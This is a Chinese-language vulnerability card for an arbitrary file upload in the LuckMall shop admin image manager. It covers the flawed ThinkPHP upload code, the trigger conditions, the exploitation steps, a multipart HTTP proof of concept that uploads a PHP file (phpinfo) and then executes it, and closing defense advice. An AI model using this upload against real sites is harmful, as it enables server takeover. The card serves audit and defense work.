---
id: web-generic-file-upload-luckmall-admin-image-upload-no-extension-php
title: LuckMall 商城后台图片管理上传无后缀校验，文件名截断重组后仍以原 php 扩展落盘可执行
type: scenario
domain: web
path: web/generic/file-upload
technique: luckmall-admin-file-upload-no-extension-check
aliases:
- LuckMall 后台任意文件上传
- 图片管理上传 php
- upload 无后缀过滤
- 文件名截断重组上传
- ThinkPHP 图片上传 getshell
tags:
- php
- thinkphp
- file-upload
- arbitrary-file-upload
- webshell
- cms
- backend
- source-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V843
  verified_at: '2026-11-16T03:12:57+08:00'
  notes: 已对照原文与21张图核对；原理/截断命名/move落盘/glob列表过滤一致；响应data实为数组已修正；原文未给版本号故未设versions
---

## 一句话结论

LuckMall 商城后台「设置中心 → 图片管理」的上传接口 `application/admin/controller/File.php::upload` 对上传文件没有任何扩展名/内容校验，只把原文件名截到最后一个点前再拼 `[luck<timestamp>luck]` 后交给 `move()` 落盘；上传 `s.php` 实测得到 `public/images/s[luck<timestamp>luck].php`，直接访问即执行（原文访问回显 phpinfo，PHP 7.1.13）。图片管理列表只 glob 图片后缀所以列表里看不到 php，但这只是显示层过滤，文件已在 Web 目录中。

## 原理

- 上传代码：
  - `$path = 'images/'; $path .= !empty($request->param('dir')) ? $request->param('dir').'/' : '';`
  - `$file = $request->file('file');`
  - `$file_name = $file->getInfo()['name'];`
  - `$file_name = substr($file_name, 0, strripos($file_name, '.')).'[luck'.time().'luck]';`
  - `$info = $file->move($path, $file_name);`
- 全程没有 `validate()`、没有扩展名白名单、没有 MIME/内容检查。文件名的截断重组只处理了「最后一个点之前的名字」，落盘时原始 `.php` 扩展名仍然保留（原文文件监控实测：`s.php` → `public/images/s[luck16441925321luck].php`），因此攻击者上传的 PHP 文件以可执行扩展名进入 Web 根下的 `public/images/`。
- 「上传后没反应」的原因：图片管理列表由 `getImagesPagination()` 生成，`$files = glob($folder.'*.{jpg,jpeg,png,gif,JPG,JPEG,PNG,GIF}', GLOB_BRACE)` 只枚举图片扩展名，php 文件不会出现在列表中；但上传接口本身已把文件落盘（原文通过文件系统监控发现文件创建），根据响应 JSON 里的相对路径直接访问即可执行。这是「展示层只认图片 ≠ 上传层做了过滤」的典型误判。
- 接口位于 admin 模块（与同文件的 delete 接口同属后台控制器），利用需要管理员会话，属于后台功能缺少服务端安全校验；与弱口令、会话劫持或后台任意用户登录漏洞组合后可从前台打通。

## 触发条件

- 攻击者已登录后台管理员账号；
- `/admin/file/upload` 接口可达，上传字段名为 `file`（可带 `dir` 参数选择 images 下的子目录）；
- `public/images/` 可写，且 Web 容器对 images 目录中的 `.php` 仍按 PHP 解析（默认 phpStudy/Apache+mod_fcgid 环境成立）；
- ThinkPHP 的 `move()` 在自定义 savename 不含扩展名时保留上传文件原始扩展名（原文环境实测成立）。

## 利用步骤

1. 登录后台，进入「设置中心 → 图片管理」，或直接构造上传请求。
2. 发送 multipart POST 到 `/admin/file/upload`，文件字段名 `file`，文件名取 `s.php`，内容为 PHP 代码（如 `<?php phpinfo();?>`）。
3. 响应 JSON 返回落盘路径，例如 `{"code":200,"data":["images/s[luck1644144508luck].php"],"message":"操作成功"}`；文件名中的 `luck<时间戳>luck` 由服务端生成，以响应为准。
4. 访问 `http://target/images/s[luck<时间戳>luck].php`，PHP 代码执行。
5. 该 php 文件不会出现在图片管理列表中（glob 只匹配图片后缀），清理/定位需按响应路径查找。

## PoC

```http
POST /admin/file/upload HTTP/1.1
Host: target
Cookie: <管理员会话 Cookie>
Content-Type: multipart/form-data; boundary=----boundary

------boundary
Content-Disposition: form-data; name="file"; filename="s.php"
Content-Type: image/png

<?php phpinfo();?>
------boundary--
```

响应示例（原文）：`{"code":200,"data":["images/s[luck1644144508luck].php"],"message":"操作成功"}`，随后访问该路径回显 phpinfo。

## 变体与关联

- 同文章的后台删除接口 `File::delete` 同样缺少路径校验，可配合删除防护文件/痕迹，见 `web-php-luckmall-admin-file-delete-filepaths-traversal-unlink`。
- 同类「后台可配置上传类型 / 上传点漏校验」问题可参考 [[web-generic-file-upload-admin-upload-type-setting-append-php]]；本卡差异是上传点直接无任何校验，且用「只截断名字不校验扩展」的命名逻辑让 php 扩展保留。
- 用户侧上传接口（`application/api` 的 Upload 类）有 `$rules = ['ext' => 'jpeg,jpg,png', 'size' => 1024*1024*4]` 并调用 `validate()`，说明系统其它上传点有白名单，唯独后台图片管理遗漏，可作为审计对照点。

## 检测与防御

- 上传接口强制服务端白名单校验：扩展名 + MIME + 文件内容魔数三重校验，禁止 `php/phtml/php5` 等可执行扩展；不要信任用户提供的文件名。
- 保存名完全服务端随机生成（不使用原始文件名和扩展名），或按 MIME 重新计算扩展名。
- 上传目录移出 Web 根，或对 `public/images/` 关闭 PHP 解析（Apache `php_flag engine off`、Nginx 对目录 `location ~ \.php$ { deny all; }` / 不转发 fpm）。
- 后台接口增加 CSRF Token、权限校验与操作审计；监控 images 目录中出现的非图片扩展文件及异常新增。
